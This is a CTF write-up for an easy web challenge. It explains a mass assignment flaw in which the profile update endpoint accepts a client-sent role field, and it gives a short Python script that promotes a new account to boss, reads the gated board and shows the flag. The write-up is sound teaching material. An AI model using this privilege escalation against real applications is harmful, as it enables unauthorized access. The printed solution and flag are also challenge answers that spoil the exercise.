# Jefe por un Dia

**Category:** Web  
**Points:** 100  
**Difficulty:** easy  
**Date solved:** 2026-12-20  
**Connection:** http://chals.tropicalhunters.com:9017  

## Challenge statement

Chispa snuck into the Troublemakers' internal panel, the one where they organize their guard shifts, but it only let her register as a plain new elf. With that role she can barely see her own little profile; the Christmas Eve guard board only opens for the gang's boss. The service restarts itself every so often. Find a way to pass yourself off as the boss long enough to open the December 24th board and see which shift they plan to leave uncovered.

## Status

Solved. Full technical write-up below.

## Analysis

`GET /` on the panel lists its own API: `POST /api/registro` to create an
account, `GET /api/perfil` / `POST /api/perfil` to read and update your own
profile, and `GET /api/turnos`, gated to the `jefe` ("boss") role, which shows
the December 24th guard board.

Registering a fresh account returns a token and confirms the assigned role:

```
POST /api/registro {"usuario": "elfo_sloty", "clave": "test1234"}
-> {"token": "...", "rol": "elfo", "mensaje": "bienvenido al taller, elfo nuevo"}
```

`GET /api/perfil` with that token echoes back the full profile document,
including the `rol` field itself:

```
{"usuario": "elfo_sloty", "rol": "elfo", "nombre_festivo": "", "nota": "recien contratado"}
```

Since the profile update endpoint is described as "actualiza tu perfil"
without saying which fields are allowed, it's worth testing whether it does
any server-side allow-listing of writable fields versus blindly updating
whatever the client sends, a classic mass assignment vulnerability. Sending
`rol` directly in the update body is the obvious first thing to try.

## Exploitation

```python
import requests

base = "http://chals.tropicalhunters.com:9017"

r = requests.post(f"{base}/api/registro", json={"usuario": "elfo_sloty", "clave": "test1234"})
token = r.json()["token"]
headers = {"X-Token": token}

# mass assignment: the update endpoint trusts whatever role the client sends
r = requests.post(f"{base}/api/perfil", headers=headers, json={"rol": "jefe"})
print(r.json())  # {"actualizado": ["rol"], "rol": "jefe", ...}

r = requests.get(f"{base}/api/turnos", headers=headers)
print(r.json())
```

With `rol` now `"jefe"`, `/api/turnos` returns the full December guard board:
the 21st through 23rd are covered, but midnight on the 24th, "the night of the
escape", was left empty, exactly the gap Chispa needed to find, along with
the flag.

## Flag

```
TH{asignacion_masiva_te_hace_jefe_98}
```
